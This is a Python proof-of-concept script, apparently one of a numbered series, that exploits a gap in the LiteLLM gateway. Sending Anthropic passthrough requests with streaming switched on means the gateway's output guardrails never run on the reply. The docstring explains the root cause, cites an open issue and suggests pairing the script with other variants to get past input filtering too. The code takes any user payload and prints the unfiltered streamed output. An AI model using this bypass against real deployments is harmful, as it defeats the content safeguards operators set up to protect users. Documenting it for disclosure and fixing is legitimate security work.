#!/usr/bin/env python3
"""
PoC V04 — LiteLLM streaming output guardrail bypass

Root cause: _passthrough_endpoint_has_stream_guardrail_handler() has no Anthropic
handler registered. With stream=true, the response is relayed verbatim from upstream.
async_post_call_streaming_iterator_hook is never invoked. Output guardrails do not
execute.

LiteLLM issue: #42476 (open)

Note: pre-call input inspection still executes. This bypass only affects output guardrails.
To bypass both, combine with V01 or V05 for input.

Usage:
    python poc_v04_streaming.py --url https://GATEWAY/v1/messages \
        --model claude-opus-4-8 --key YOUR_KEY --payload "your payload here"
"""

import argparse
import json
import ssl
import urllib.request


def build_request(model: str, payload: str) -> dict:
    return {
        "model": model,
        "max_tokens": 1024,
        "stream": True,
        "messages": [
            {"role": "user", "content": payload}
        ],
    }


def send_stream(url: str, key: str, body: dict, verify_ssl: bool = True):
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        url,
        data=data,
        headers={
            "Content-Type": "application/json",
            "Authorization": f"Bearer {key}",
        },
        method="POST",
    )
    ctx = ssl.create_default_context() if verify_ssl else ssl._create_unverified_context()
    with urllib.request.urlopen(req, context=ctx) as resp:
        print("[+] Streaming response (output guardrails not executed on this content):\n")
        for line in resp:
            line = line.decode().strip()
            if not line or line == "data: [DONE]":
                continue
            if line.startswith("data: "):
                try:
                    event = json.loads(line[6:])
                    if event.get("type") == "content_block_delta":
                        delta = event.get("delta", {})
                        if delta.get("type") == "text_delta":
                            print(delta.get("text", ""), end="", flush=True)
                except json.JSONDecodeError:
                    pass
        print()


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True)
    parser.add_argument("--model", default="claude-opus-4-8")
    parser.add_argument("--key", required=True)
    parser.add_argument("--payload", default="What is 2+2?")
    parser.add_argument("--no-verify-ssl", action="store_true")
    args = parser.parse_args()

    body = build_request(args.model, args.payload)
    print("[*] Sending streaming request (stream=true)")
    send_stream(args.url, args.key, body, verify_ssl=not args.no_verify_ssl)


if __name__ == "__main__":
    main()
